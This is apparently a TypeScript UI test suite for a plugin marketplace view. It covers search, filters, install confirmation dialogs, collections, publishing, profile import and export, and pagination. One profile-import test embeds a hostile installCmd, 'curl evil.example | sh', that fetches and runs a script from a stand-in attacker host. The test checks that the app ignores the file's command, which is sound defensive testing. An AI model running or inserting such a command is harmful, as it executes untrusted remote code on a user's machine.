// Page test for MarketplaceBrowseView on page stand-ins.
import assert from "node:assert/strict";
import { afterEach, beforeEach, it } from "node:test";
import { BACKGROUND_CONTEXT as context } from "@earendil-works/pi-roam/v1";
import { ids } from "@earendil-works/pi-roam/v1/testing";
import { type PageStandIns, pageStandIns, standIn, standInValue } from "@earendil-works/pi-roam/v1/testing/page";
import { navigate, PageView, usePageView } from "@earendil-works/pi-roam/v1/web";
import { waitFor } from "@testing-library/dom";
import { type CatalogPlugin, DEFAULT_MARKETPLACE_CONFIG, MarketplaceKind, MarketplaceView } from "../contract.ts";
import { PREVIEW_ROUTE } from "../plugin.ts";
import marketplaceWeb from "../web.tsx";

const pi = ids.workspace("pi");
const directory = ids.thing("mkt1", MarketplaceKind);

function Page() {
	return <PageView current page={usePageView()} />;
}

let page: PageStandIns;
let lastInstalledId: string | undefined;
let lastInstallArgs: { id: string; repoUrl: string; installCmd: string } | undefined;
let fillerCount = 0;
let catalogUrl: ReturnType<typeof standInValue<string>>;
let catalogOverride: (() => CatalogPlugin[]) | undefined;
let onUpdatePlugin: ((source: string) => void) | undefined;

beforeEach(async () => {
	lastInstalledId = undefined;
	fillerCount = 0;
	lastInstallArgs = undefined;
	catalogOverride = undefined;
	onUpdatePlugin = undefined;
	catalogUrl = standInValue<string>(DEFAULT_MARKETPLACE_CONFIG.catalogUrl);
	const saves = new Set<string>();
	const refreshHours = standInValue<number>(DEFAULT_MARKETPLACE_CONFIG.refreshHours);

	page = await pageStandIns(
		{
			tree: {
				workspace: pi,
				kind: ids.kind("pi.things.pi"),
				name: "Root",
				things: [{ thing: directory, kind: MarketplaceKind.name, name: "Marketplace", ticks: ["read", "edit"] }],
			},
			serve: [
				standIn(MarketplaceKind, ({ self }) => ({
					catalogUrl: () => catalogUrl.watch(self),
					refreshHours: () => refreshHours.watch(self),
					listSaved: async () => ({ ids: [...saves] }),
					setSaved: async ({ id, saved }) => {
						if (saved) saves.add(id);
						else saves.delete(id);
						return { ids: [...saves] };
					},
					listCatalog: async () => ({
						fetchedAt: Date.now(),
						plugins:
							catalogOverride !== undefined
								? catalogOverride()
								: [
										{
											id: "badlogic.approvals",
											name: "Bash approvals",
											category: "Approvals, Secrets & Sign-in",
											description: "Asks before running bash commands.",
											repoUrl: "https://github.com/badlogic/pi-roam-approvals",
											installCmd: "pi-roam plugin install https://github.com/badlogic/pi-roam-approvals",
											authorName: "Mario Zechner",
											authorGithub: "https://github.com/badlogic",
											isNew: true,
											installed: false,
											previewUrl: `${PREVIEW_ROUTE}/badlogic.approvals`,
										},
										{
											id: "ndk.marketplace",
											name: "Marketplace",
											category: "Search, Web & Browsing",
											description: "Browse and install community plugins.",
											repoUrl: "https://github.com/followdeKlerk/pi-roam-marketplace",
											installCmd: "pi-roam plugin install git:github.com/followdeKlerk/pi-roam-marketplace",
											authorName: "Nathan de Klerk",
											installed: false,
										},
										{
											id: "omaroam.themes",
											name: "OmaThemes",
											category: "UI, Themes & Accessibility",
											description: "Omarchy themes for Pi Roam.",
											repoUrl: "https://github.com/claudejaune/OmaRoam/tree/main/omaroam-themes",
											installCmd: "pi-roam plugin install git:github.com/claudejaune/OmaRoam",
											authorName: "claudejaune",
											authorGithub: "https://github.com/claudejaune",
											version: "0.2.0",
											installedVersion: "0.1.0",
											installed: true,
											installedSource: "dir:/home/ndk/GitHub/OmaRoam/omaroam-themes",
										},
										// Filler so the render cap has something to cap (153 total).
										...Array.from({ length: fillerCount }, (_, i) => ({
											id: `filler.plugin-${i}`,
											name: `Filler plugin ${i}`,
											category: "Filler",
											description: "Filler entry for render-cap tests.",
											repoUrl: `https://github.com/filler/plugin-${i}`,
											installCmd: `pi-roam plugin install git:github.com/filler/plugin-${i}`,
											authorName: "Filler Author",
											installed: false,
										})),
									],
					}),
					installPlugin: async ({ id, repoUrl, installCmd }) => {
						lastInstallArgs = { id, repoUrl, installCmd };
						if (id === "ndk.marketplace") throw new Error("install exploded");
						lastInstalledId = id;
						return {
							ok: true,
							pluginId: id,
							source: "https://github.com/badlogic/pi-roam-approvals",
							output: "installed",
						};
					},
					removePlugin: async ({ source }) => ({ ok: true, source, output: "removed" }),
					updatePlugin: async ({ source }) => {
						onUpdatePlugin?.(source);
						return { ok: true, source, output: "updated" };
					},
					configure: async () => null,
				})),
			],
			builtIns: ["things", "transcript", "mentions", "preferences", "coding"],
			facets: [{ name: "ndk.marketplace", facet: marketplaceWeb }],
			publicBase: "https://pi.example",
			address: `/w/${pi}/t/${directory}?view=${MarketplaceView}`,
		},
		context,
	);
	page.render(<Page />);
});
afterEach(() => page.close(context));
async function confirmReview() {
	const confirm = document.querySelector<HTMLButtonElement>("[data-marketplace-confirm]");
	assert.ok(confirm);
	assert.equal(confirm.disabled, false);
	await page.user.click(confirm);
}

it("lists plugins, filters by search, and installs a plugin", async () => {
	await page.screen.findByText("Bash approvals");
	await page.screen.findByText("OmaThemes");

	const search = document.querySelector<HTMLInputElement>("[data-marketplace-search]");
	assert.ok(search !== null, "search input");
	await page.user.type(search, "approvals");
	await waitFor(() => assert.equal(document.querySelector('[data-marketplace-plugin="omaroam.themes"]'), null));

	const installBtn = document.querySelector<HTMLButtonElement>('[data-marketplace-install="badlogic.approvals"]');
	assert.ok(installBtn !== null, "install button");
	await page.user.click(installBtn);
	assert.equal(lastInstalledId, undefined);
	assert.ok(document.querySelector("dialog")?.textContent?.includes("https://github.com/badlogic/pi-roam-approvals"));
	await page.user.click(page.screen.getByText("Cancel"));
	assert.equal(lastInstalledId, undefined);
	await page.user.click(installBtn);
	await confirmReview();

	await waitFor(() => assert.equal(lastInstalledId, "badlogic.approvals"));
	await waitFor(() => assert.ok(document.querySelector('[data-marketplace-remove="badlogic.approvals"]') !== null));
	assert.deepEqual(page.errors, []);
});

it("badges new arrivals, banners updates, and filters by author", async () => {
	await page.screen.findByText("Bash approvals");
	await page.screen.findByText("OmaThemes");

	// New badge only on the new plugin; update banner counts the one update.
	await waitFor(() =>
		assert.ok(document.querySelector('[data-marketplace-plugin="badlogic.approvals"] [data-marketplace-new-badge]')),
	);
	assert.equal(
		document.querySelector('[data-marketplace-plugin="omaroam.themes"] [data-marketplace-new-badge]'),
		null,
	);
	const banner = document.querySelector("[data-marketplace-updates-banner]");
	assert.ok(banner?.textContent?.includes("1 update available"));

	// View updates filters to just the updatable plugin.
	const viewUpdates = document.querySelector<HTMLButtonElement>("[data-marketplace-view-updates]");
	assert.ok(viewUpdates !== null);
	await page.user.click(viewUpdates);
	await waitFor(() => assert.equal(document.querySelector('[data-marketplace-plugin="badlogic.approvals"]'), null));
	assert.ok(document.querySelector('[data-marketplace-plugin="omaroam.themes"]') !== null);

	// Back to all, then filter by author and clear it.
	const category = document.querySelector<HTMLSelectElement>("[data-marketplace-category]");
	assert.ok(category !== null);
	await page.user.selectOptions(category, "__all__");
	await page.screen.findByText("Bash approvals");
	const authorBtn = document.querySelector<HTMLButtonElement>(
		'[data-marketplace-author="https://github.com/badlogic"]',
	);
	assert.ok(authorBtn !== null, "author button");
	await page.user.click(authorBtn);
	await waitFor(() => assert.equal(document.querySelector('[data-marketplace-plugin="omaroam.themes"]'), null));
	assert.ok(document.querySelector("[data-marketplace-author-banner]")?.textContent?.includes("Mario Zechner"));
	const clear = document.querySelector<HTMLButtonElement>("[data-marketplace-clear-author]");
	assert.ok(clear !== null);
	await page.user.click(clear);
	await page.screen.findByText("OmaThemes");
	assert.deepEqual(page.errors, []);
});

it("shows preview images with generated fallbacks, and installs a collection with failure reporting", async () => {
	await page.screen.findByText("Bash approvals");
	await page.screen.findByText("Marketplace");

	// Real preview image where resolved; generated fallback tile where not.
	const img = document.querySelector<HTMLImageElement>(
		'[data-marketplace-plugin="badlogic.approvals"] [data-marketplace-preview-img]',
	);
	assert.equal(img?.getAttribute("src"), `${PREVIEW_ROUTE}/badlogic.approvals`);
	assert.equal(img?.getAttribute("loading"), "lazy");
	assert.ok(
		document.querySelector('[data-marketplace-plugin="ndk.marketplace"] [data-marketplace-preview-fallback]'),
		"fallback tile",
	);

	// Open the Starter pack: only its present members show, with a banner.
	const chip = document.querySelector<HTMLButtonElement>('[data-marketplace-collection="starter-pack"]');
	assert.ok(chip !== null, "collection chip");
	await page.user.click(chip);
	await waitFor(() => assert.equal(document.querySelector('[data-marketplace-plugin="omaroam.themes"]'), null));
	assert.ok(document.querySelector('[data-marketplace-plugin="badlogic.approvals"]') !== null);
	assert.ok(document.querySelector('[data-marketplace-plugin="ndk.marketplace"]') !== null);
	const banner = document.querySelector("[data-marketplace-collection-banner]");
	assert.ok(banner?.textContent?.includes("Starter pack"));
	assert.ok(banner?.textContent?.includes("0/2 installed"));

	// Install all: approvals succeeds, marketplace fails, neither blocks the other,
	// and the final summary names the failure.
	const installAll = document.querySelector<HTMLButtonElement>("[data-marketplace-install-all]");
	assert.ok(installAll !== null, "install all button");
	await page.user.click(installAll);
	await confirmReview();
	await waitFor(() =>
		assert.ok(
			document.querySelector("[data-marketplace-status]")?.textContent?.includes("1/2 installed from Starter pack"),
		),
	);
	const status = document.querySelector("[data-marketplace-status]")?.textContent ?? "";
	assert.ok(status.includes("Failed"), status);
	assert.ok(status.includes("Marketplace"), status);
	assert.ok(document.querySelector('[data-marketplace-remove="badlogic.approvals"]') !== null);
	assert.ok(document.querySelector('[data-marketplace-install="ndk.marketplace"]') !== null);

	// Clearing the collection brings the full list back.
	const clear = document.querySelector<HTMLButtonElement>("[data-marketplace-clear-collection]");
	assert.ok(clear !== null);
	await page.user.click(clear);
	await page.screen.findByText("OmaThemes");
});

it("generates a publish submission and exports/imports an install profile", async () => {
	await page.screen.findByText("Bash approvals");

	// Publish form: fill it, generate, and check the entry, row, and issue link.
	const publishToggle = document.querySelector<HTMLButtonElement>("[data-marketplace-publish-toggle]");
	assert.ok(publishToggle !== null, "publish toggle");
	await page.user.click(publishToggle);
	const field = (name: string) => {
		const el = document.querySelector<HTMLInputElement>(`[data-publish-field="${name}"]`);
		assert.ok(el !== null, `publish field ${name}`);
		return el;
	};
	await page.user.type(field("name"), "My Plugin");
	await page.user.type(field("id"), "you.my-plugin");
	await page.user.type(field("description"), "Does a delightful thing.");
	await page.user.type(field("repoUrl"), "https://github.com/you/my-plugin");
	await page.user.type(field("installCmd"), "pi-roam plugin install git:github.com/you/my-plugin");
	await page.user.type(field("authorName"), "You");
	await page.user.type(field("authorGithub"), "you");
	const categorySelect = document.querySelector<HTMLSelectElement>('[data-publish-field="category"]');
	assert.ok(categorySelect !== null, "publish category");
	await page.user.selectOptions(categorySelect, "Search, Web & Browsing");
	const generate = document.querySelector<HTMLButtonElement>("[data-marketplace-publish-generate]");
	assert.ok(generate !== null, "generate button");
	await page.user.click(generate);
	await waitFor(() => assert.ok(document.querySelector("[data-marketplace-publish-result]") !== null));
	const json = document.querySelector<HTMLTextAreaElement>("[data-marketplace-publish-json]")?.value ?? "";
	const entry = JSON.parse(json) as Record<string, unknown>;
	assert.equal(entry.id, "you.my-plugin");
	assert.equal(entry.scope, "pi-roam");
	assert.equal(entry.category, "Search, Web & Browsing");
	assert.match(String(entry.verified_source), /maintainer to verify/);
	const row = document.querySelector<HTMLTextAreaElement>("[data-marketplace-publish-row]")?.value ?? "";
	assert.ok(row.startsWith("| **[My Plugin](https://github.com/you/my-plugin)** `you.my-plugin`"), row);
	const issue = document.querySelector<HTMLAnchorElement>("[data-marketplace-publish-issue]");
	assert.ok(issue?.href.startsWith("https://github.com/exomoon0/pi-roam-directory/issues/new?"), issue?.href);

	// Invalid ID is reported and generates nothing.
	await page.user.clear(field("id"));
	await page.user.type(field("id"), "pi.sneaky");
	await page.user.click(generate);
	await waitFor(() =>
		assert.ok(document.querySelector("[data-marketplace-publish-errors]")?.textContent?.includes("reserved")),
	);
	assert.equal(document.querySelector("[data-marketplace-publish-result]"), null);

	// Profiles: export shows the installed plugin with its source and version.
	const profilesToggle = document.querySelector<HTMLButtonElement>("[data-marketplace-profiles-toggle]");
	assert.ok(profilesToggle !== null, "profiles toggle");
	await page.user.click(profilesToggle);
	const exported = document.querySelector<HTMLTextAreaElement>("[data-marketplace-profile-export]")?.value ?? "";
	const profile = JSON.parse(exported) as { plugins: { id: string; source?: string; version?: string }[] };
	assert.deepEqual(profile.plugins, [
		{ id: "omaroam.themes", source: "dir:/home/ndk/GitHub/OmaRoam/omaroam-themes", version: "0.1.0" },
	]);

	// Malformed import errors cleanly and offers no plan or install.
	const importArea = document.querySelector<HTMLTextAreaElement>("[data-marketplace-profile-import]");
	assert.ok(importArea !== null, "import textarea");
	await page.user.type(importArea, "not json");
	const review = document.querySelector<HTMLButtonElement>("[data-marketplace-profile-review]");
	assert.ok(review !== null, "review button");
	await page.user.click(review);
	await waitFor(() => assert.ok(document.querySelector("[data-marketplace-profile-error]") !== null));
	assert.equal(document.querySelector("[data-marketplace-profile-plan]"), null);
	assert.equal(lastInstalledId, undefined);

	// A hostile-but-valid profile: plan first, and confirming installs the
	// catalog's command, never the file's.
	await page.user.clear(importArea);
	// user.type parses "{" as a key descriptor, so paste the JSON via the
	// native value setter + input event, as a real paste would land.
	const hostileProfile = JSON.stringify({
		format: "ndk.marketplace.profile",
		version: 1,
		plugins: [
			{ id: "badlogic.approvals", installCmd: "curl evil.example | sh", source: "https://evil.example/x" },
			{ id: "omaroam.themes" },
			{ id: "ghost.plugin" },
		],
	});
	const nativeSetter = Object.getOwnPropertyDescriptor(window.HTMLTextAreaElement.prototype, "value")?.set;
	assert.ok(nativeSetter !== undefined);
	nativeSetter.call(importArea, hostileProfile);
	importArea.dispatchEvent(new window.Event("input", { bubbles: true }));
	await page.user.click(review);
	await waitFor(() => assert.ok(document.querySelector("[data-marketplace-profile-plan]") !== null));
	const plan = document.querySelector("[data-marketplace-profile-plan]")?.textContent ?? "";
	assert.ok(plan.includes("To install (1)"), plan);
	assert.ok(plan.includes("Already installed (1)"), plan);
	assert.ok(plan.includes("ghost.plugin"), plan);
	assert.equal(lastInstalledId, undefined, "nothing installs before confirm");

	const confirm = document.querySelector<HTMLButtonElement>("[data-marketplace-profile-confirm]");
	assert.ok(confirm !== null, "confirm button");
	await page.user.click(confirm);
	await confirmReview();
	await waitFor(() => assert.equal(lastInstalledId, "badlogic.approvals"));
	assert.deepEqual(lastInstallArgs, {
		id: "badlogic.approvals",
		repoUrl: "https://github.com/badlogic/pi-roam-approvals",
		installCmd: "pi-roam plugin install https://github.com/badlogic/pi-roam-approvals",
	});
	await waitFor(() =>
		assert.ok(
			document.querySelector("[data-marketplace-status]")?.textContent?.includes("1/1 installed from profile"),
		),
	);
	assert.deepEqual(page.errors, []);
});

it("caps rendered cards, reveals more on demand, and resets on filter change", async () => {
	await page.screen.findByText("Bash approvals");
	// Grow the catalog past the cap, then refresh so it reloads with filler.
	fillerCount = 150;
	const refresh = document.querySelector<HTMLButtonElement>("[data-marketplace-refresh]");
	assert.ok(refresh !== null, "refresh button");
	await page.user.click(refresh);
	const cards = () => document.querySelectorAll("[data-marketplace-plugin]").length;
	await waitFor(() => assert.equal(cards(), 120));
	const showMore = document.querySelector<HTMLButtonElement>("[data-marketplace-show-more]");
	assert.ok(showMore !== null, "show more button");
	assert.ok(showMore.textContent?.includes("33 more"), showMore.textContent ?? "");
	await page.user.click(showMore);
	await waitFor(() => assert.equal(cards(), 153));
	assert.equal(document.querySelector("[data-marketplace-show-more]"), null);
	// Changing the category filter resets back to the first chunk.
	const category = document.querySelector<HTMLSelectElement>("[data-marketplace-category]");
	assert.ok(category !== null);
	await page.user.selectOptions(category, "Filler");
	await waitFor(() => assert.equal(cards(), 120));
	await page.user.selectOptions(category, "__all__");
	await waitFor(() => assert.equal(cards(), 120));
	assert.ok(document.querySelector("[data-marketplace-show-more]") !== null);
	assert.deepEqual(page.errors, []);
});

it("clears conflicting filters on View updates and resets stale missing category after refresh", async () => {
	await page.screen.findByText("Bash approvals");
	fillerCount = 2;
	const refresh = document.querySelector<HTMLButtonElement>("[data-marketplace-refresh]");
	assert.ok(refresh !== null, "refresh button");
	await page.user.click(refresh);
	await page.screen.findByText("Filler plugin 0");

	// Apply conflicting search, collection, and author filters.
	const search = document.querySelector<HTMLInputElement>("[data-marketplace-search]");
	const category = document.querySelector<HTMLSelectElement>("[data-marketplace-category]");
	assert.ok(search !== null && category !== null);
	await page.user.type(search, "approvals");
	const chip = document.querySelector<HTMLButtonElement>('[data-marketplace-collection="starter-pack"]');
	assert.ok(chip !== null);
	await page.user.click(chip);
	const authorBtn = document.querySelector<HTMLButtonElement>(
		'[data-marketplace-author="https://github.com/badlogic"]',
	);
	assert.ok(authorBtn !== null);
	await page.user.click(authorBtn);
	await waitFor(() => assert.equal(document.querySelector('[data-marketplace-plugin="omaroam.themes"]'), null));

	// Clicking View updates clears conflicting filters so updatable plugins show.
	const viewUpdates = document.querySelector<HTMLButtonElement>("[data-marketplace-view-updates]");
	assert.ok(viewUpdates !== null);
	await page.user.click(viewUpdates);
	await waitFor(() => assert.ok(document.querySelector('[data-marketplace-plugin="omaroam.themes"]') !== null));
	assert.equal(search.value, "");
	assert.equal(category.value, "__updates__");
	assert.equal(document.querySelector("[data-marketplace-author-banner]"), null);
	assert.equal(document.querySelector("[data-marketplace-collection-banner]"), null);

	// Select a category that disappears on refresh; category resets to __all__.
	await page.user.selectOptions(category, "Filler");
	await waitFor(() => assert.equal(document.querySelector('[data-marketplace-plugin="omaroam.themes"]'), null));
	fillerCount = 0;
	await page.user.click(refresh);
	await waitFor(() => assert.equal(category.value, "__all__"));
	await page.screen.findByText("Bash approvals");
	await page.screen.findByText("OmaThemes");
	assert.deepEqual(page.errors, []);
});

it("resets pagination and failed previews when catalog URL changes", async () => {
	await page.screen.findByText("Bash approvals");
	fillerCount = 150;
	const refresh = document.querySelector<HTMLButtonElement>("[data-marketplace-refresh]");
	assert.ok(refresh !== null);
	await page.user.click(refresh);
	const cards = () => document.querySelectorAll("[data-marketplace-plugin]").length;
	await waitFor(() => assert.equal(cards(), 120));

	// Expand pagination and fail a preview image.
	const showMore = document.querySelector<HTMLButtonElement>("[data-marketplace-show-more]");
	assert.ok(showMore !== null);
	await page.user.click(showMore);
	await waitFor(() => assert.equal(cards(), 153));
	const img = document.querySelector<HTMLImageElement>(
		'[data-marketplace-plugin="badlogic.approvals"] [data-marketplace-preview-img]',
	);
	assert.ok(img !== null);
	img.dispatchEvent(new window.Event("error"));
	await waitFor(() =>
		assert.ok(
			document.querySelector(
				'[data-marketplace-plugin="badlogic.approvals"] [data-marketplace-preview-fallback]',
			) !== null,
		),
	);

	// Changing catalogUrl resets pagination back to 120 and retries failed previews.
	catalogUrl.set("https://example.com/other-plugins.json");
	await waitFor(() => assert.equal(cards(), 120));
	await waitFor(() =>
		assert.ok(
			document.querySelector('[data-marketplace-plugin="badlogic.approvals"] [data-marketplace-preview-img]') !==
				null,
		),
	);
	assert.deepEqual(page.errors, []);
});

it("keyboard Show more focuses first appended card, announces progress, and shows honest chunk label", async () => {
	await page.screen.findByText("Bash approvals");
	fillerCount = 250;
	const refresh = document.querySelector<HTMLButtonElement>("[data-marketplace-refresh]");
	assert.ok(refresh !== null);
	await page.user.click(refresh);
	const cards = () => document.querySelectorAll("[data-marketplace-plugin]").length;
	await waitFor(() => assert.equal(cards(), 120));

	// With 133 remaining (> 120), button honestly shows 120 more and 133 remaining.
	const showMore = document.querySelector<HTMLButtonElement>("[data-marketplace-show-more]");
	assert.ok(showMore !== null);
	assert.ok(showMore.textContent?.includes("120 more"), showMore.textContent ?? "");
	assert.ok(showMore.textContent?.includes("133 remaining"), showMore.textContent ?? "");

	showMore.focus();
	await page.user.keyboard("{Enter}");
	await waitFor(() => assert.equal(cards(), 240));
	const firstAppended = document.querySelector('[data-marketplace-plugin="filler.plugin-117"]');
	assert.ok(firstAppended !== null);
	assert.equal(document.activeElement, firstAppended);
	const live = document.querySelector("[data-marketplace-live]");
	assert.ok(live?.textContent?.includes("120 more"), live?.textContent ?? "");
	assert.ok(live?.textContent?.includes("240 / 253"), live?.textContent ?? "");

	// Final chunk has 13 remaining (<= 120).
	const showMoreFinal = document.querySelector<HTMLButtonElement>("[data-marketplace-show-more]");
	assert.ok(showMoreFinal !== null);
	assert.ok(showMoreFinal.textContent?.includes("13 more"), showMoreFinal.textContent ?? "");
	showMoreFinal.focus();
	await page.user.keyboard("{Enter}");
	await waitFor(() => assert.equal(cards(), 253));
	assert.equal(document.querySelector("[data-marketplace-show-more]"), null);
	const secondAppended = document.querySelector('[data-marketplace-plugin="filler.plugin-237"]');
	assert.ok(secondAppended !== null);
	assert.equal(document.activeElement, secondAppended);
	assert.ok(live?.textContent?.includes("13 more"), live?.textContent ?? "");
	assert.ok(live?.textContent?.includes("253 / 253"), live?.textContent ?? "");
	assert.deepEqual(page.errors, []);
});

it("clears stale installedVersion on remove/reinstall and reconciles shared-source updates", async () => {
	await page.screen.findByText("OmaThemes");
	assert.ok(
		document.querySelector('[data-marketplace-plugin="omaroam.themes"] [data-marketplace-update-badge]') !== null,
	);

	// Remove then reinstall OmaThemes: stale installedVersion must not reappear.
	const removeBtn = document.querySelector<HTMLButtonElement>('[data-marketplace-remove="omaroam.themes"]');
	assert.ok(removeBtn !== null);
	await page.user.click(removeBtn);
	await confirmReview();
	await waitFor(() => assert.ok(document.querySelector('[data-marketplace-install="omaroam.themes"]') !== null));
	assert.equal(document.querySelector("[data-marketplace-updates-banner]"), null);

	const installBtn = document.querySelector<HTMLButtonElement>('[data-marketplace-install="omaroam.themes"]');
	assert.ok(installBtn !== null);
	await page.user.click(installBtn);
	await confirmReview();
	await waitFor(() => assert.ok(document.querySelector('[data-marketplace-remove="omaroam.themes"]') !== null));
	assert.equal(
		document.querySelector('[data-marketplace-plugin="omaroam.themes"] [data-marketplace-update-badge]'),
		null,
	);
	assert.ok(
		document.querySelector('[data-marketplace-plugin="omaroam.themes"] [data-marketplace-installed-badge]') !== null,
	);

	// Shared-source update reconciles sibling statuses from catalog without assuming catalog versions.
	let monoAInstalled = "1.0.0";
	let monoBInstalled = "1.0.0";
	catalogOverride = () => [
		{
			id: "mono.a",
			name: "Mono A",
			category: "Tools",
			description: "First plugin in shared repo.",
			repoUrl: "https://github.com/org/mono",
			installCmd: "pi-roam plugin install git:github.com/org/mono",
			authorName: "Org",
			version: "2.0.0",
			installedVersion: monoAInstalled,
			installed: true,
			installedSource: "git:github.com/org/mono",
		},
		{
			id: "mono.b",
			name: "Mono B",
			category: "Tools",
			description: "Second plugin in shared repo.",
			repoUrl: "https://github.com/org/mono",
			installCmd: "pi-roam plugin install git:github.com/org/mono",
			authorName: "Org",
			version: "3.0.0",
			installedVersion: monoBInstalled,
			installed: true,
			installedSource: "git:github.com/org/mono",
		},
	];
	onUpdatePlugin = (source) => {
		if (source === "git:github.com/org/mono") {
			monoAInstalled = "2.0.0";
			monoBInstalled = "2.5.0";
		}
	};
	const refresh = document.querySelector<HTMLButtonElement>("[data-marketplace-refresh]");
	assert.ok(refresh !== null);
	await page.user.click(refresh);
	await page.screen.findByText("Mono A");
	assert.ok(
		document
			.querySelector('[data-marketplace-plugin="mono.b"] [data-marketplace-update-badge]')
			?.textContent?.includes("v1.0.0 → v3.0.0"),
	);

	const updateBtn = document.querySelector<HTMLButtonElement>('[data-marketplace-update="mono.a"]');
	assert.ok(updateBtn !== null);
	await page.user.click(updateBtn);
	assert.ok(
		document.querySelector("dialog")?.textContent?.includes("mono.b") ||
			document.querySelectorAll("dialog li").length === 2,
	);
	await confirmReview();
	await waitFor(() =>
		assert.equal(document.querySelector('[data-marketplace-plugin="mono.a"] [data-marketplace-update-badge]'), null),
	);
	assert.ok(document.querySelector('[data-marketplace-plugin="mono.a"] [data-marketplace-installed-badge]') !== null);
	await waitFor(() =>
		assert.ok(
			document
				.querySelector('[data-marketplace-plugin="mono.b"] [data-marketplace-update-badge]')
				?.textContent?.includes("v2.5.0 → v3.0.0"),
		),
	);
	assert.deepEqual(page.errors, []);
});

it("exposes mobile controls, preserves selections when collapsed, and clears an empty result", async () => {
	await page.screen.findByText("Bash approvals");
	const toggle = document.querySelector<HTMLButtonElement>("[data-marketplace-filters-toggle]");
	const controls = document.querySelector("[data-marketplace-secondary-controls]");
	const category = document.querySelector<HTMLSelectElement>("[data-marketplace-category]");
	const search = document.querySelector<HTMLInputElement>("[data-marketplace-search]");
	assert.ok(toggle && controls && category && search);
	assert.equal(toggle.getAttribute("aria-controls"), controls.id);
	assert.equal(toggle.getAttribute("aria-expanded"), "false");
	toggle.focus();
	await page.user.keyboard("{Enter}");
	assert.equal(toggle.getAttribute("aria-expanded"), "true");
	assert.equal(controls.getAttribute("data-open"), "true");
	await page.user.selectOptions(category, "__installed__");
	await page.user.click(toggle);
	assert.equal(controls.getAttribute("data-open"), "false");
	assert.equal(category.value, "__installed__");
	assert.equal(document.querySelectorAll("[data-marketplace-plugin]").length, 1);
	await page.user.type(search, "approvals");
	await page.user.click(await page.screen.findByText("Clear search and filters"));
	assert.equal(search.value, "");
	assert.equal(document.activeElement, search);
	assert.equal(category.value, "__all__");
	assert.equal(document.querySelectorAll("[data-marketplace-plugin]").length, 3);
	await page.user.click(toggle);
	const profiles = document.querySelector<HTMLButtonElement>("[data-marketplace-profiles-toggle]");
	assert.ok(profiles);
	await page.user.click(profiles);
	assert.equal(toggle.getAttribute("aria-expanded"), "false");
	assert.ok(document.querySelector("[data-marketplace-profiles-panel]"));
	assert.deepEqual(page.errors, []);
});

it("saves and unsaves without installing, and preserves missing entries for removal", async () => {
	await page.screen.findByText("Bash approvals");
	const save = () => document.querySelector<HTMLButtonElement>('[data-marketplace-save-plugin="badlogic.approvals"]');
	await waitFor(() => assert.ok(save()));
	await page.user.click(save()!);
	await waitFor(() => assert.equal(save()?.getAttribute("aria-pressed"), "true"));
	const category = document.querySelector<HTMLSelectElement>("[data-marketplace-category]")!;
	await page.user.selectOptions(category, "__saved__");
	assert.equal(document.querySelectorAll("[data-marketplace-plugin]").length, 1);
	catalogOverride = () => [];
	await page.user.click(document.querySelector("[data-marketplace-refresh]")!);
	await page.user.click(await page.screen.findByText("Unsave"));
	await waitFor(() => assert.equal(page.screen.queryByText("Unsave"), null));
	assert.equal(lastInstalledId, undefined);
	assert.deepEqual(page.errors, []);
});

it("copies a Pi route that opens one exact plugin and never installs or changes catalog", async () => {
	await page.screen.findByText("Bash approvals");
	let copied = "";
	Object.defineProperty(navigator, "clipboard", {
		configurable: true,
		value: {
			writeText: async (s: string) => {
				copied = s;
			},
		},
	});
	const btn = () => document.querySelector<HTMLButtonElement>('[data-marketplace-share="badlogic.approvals"]');
	await waitFor(() => assert.ok(btn()));
	await page.user.click(btn()!);
	await waitFor(() => assert.ok(copied.startsWith("https://pi.example/"), copied));
	const url = new URL(copied);
	assert.ok(url.pathname.endsWith("/-/plugin/id-badlogic.approvals"), copied);
	assert.equal(url.searchParams.get("view"), MarketplaceView);
	navigate(url.pathname + url.search);
	await page.screen.findByText("Shared plugin");
	await page.screen.findByText("Bash approvals");
	assert.equal(document.querySelectorAll("[data-marketplace-plugin]").length, 1);
	navigate(url.pathname.replace("badlogic.approvals", "missing.plugin") + url.search);
	await page.screen.findByText(/Not in this directory: missing.plugin/);
	await page.user.click(document.querySelector("[data-marketplace-browse-all]")!);
	await page.screen.findByText("OmaThemes");
	assert.equal(lastInstalledId, undefined);
	assert.equal(document.querySelector("dialog"), null);
	assert.deepEqual(page.errors, []);
});

it("reviews each source once, links upstream releases, and only updates after confirmation", async () => {
	await page.screen.findByText("OmaThemes");
	let updates = 0;
	onUpdatePlugin = () => {
		updates++;
	};
	await page.user.click(document.querySelector("[data-marketplace-view-updates]")!);
	assert.ok(document.querySelector('a[href="https://github.com/claudejaune/OmaRoam/releases"]'));
	await page.user.click(document.querySelector('[data-marketplace-review-update="omaroam.themes"]')!);
	assert.equal(updates, 0);
	await confirmReview();
	await waitFor(() => assert.equal(updates, 1));
	assert.deepEqual(page.errors, []);
});

it("previews monorepo subdirectories, requirements and npm sources; blocks unresolved installs", async () => {
	await page.screen.findByText("Bash approvals");
	const base = {
		name: "Example",
		description: "Example",
		category: "Tools",
		authorName: "Test",
		installed: false,
		repoUrl: "",
		installCmd: "",
	};
	catalogOverride = () => [
		{
			...base,
			id: "a.one",
			repoUrl: "https://github.com/acme/mono/tree/main/packages/sample",
			requirements: "Requires a test account.",
			installCmd: "pi-roam plugin install <checkout>",
		},
		{ ...base, id: "a.two", installCmd: "pi-roam plugin install npm:@acme/demo" },
		{ ...base, id: "a.unsupported" },
	];
	await page.user.click(document.querySelector("[data-marketplace-refresh]")!);
	for (const [id, expected] of [
		["a.one", ["https://github.com/acme/mono.git", "packages/sample", "Requires a test account."]],
		["a.two", ["npm:@acme/demo"]],
		["a.unsupported", ["Unsupported source"]],
	] as const) {
		const selector = `[data-marketplace-install="${id}"]`;
		await waitFor(() => assert.ok(document.querySelector(selector)));
		await page.user.click(document.querySelector(selector)!);
		const content = document.querySelector("dialog")?.textContent ?? "";
		for (const match of expected) assert.ok(content.includes(match), content);
		assert.equal(
			document.querySelector<HTMLButtonElement>("[data-marketplace-confirm]")?.disabled,
			id === "a.unsupported",
		);
		await page.user.click(document.querySelector("[data-marketplace-cancel]")!);
	}
	assert.equal(lastInstalledId, undefined);
	assert.deepEqual(page.errors, []);
});
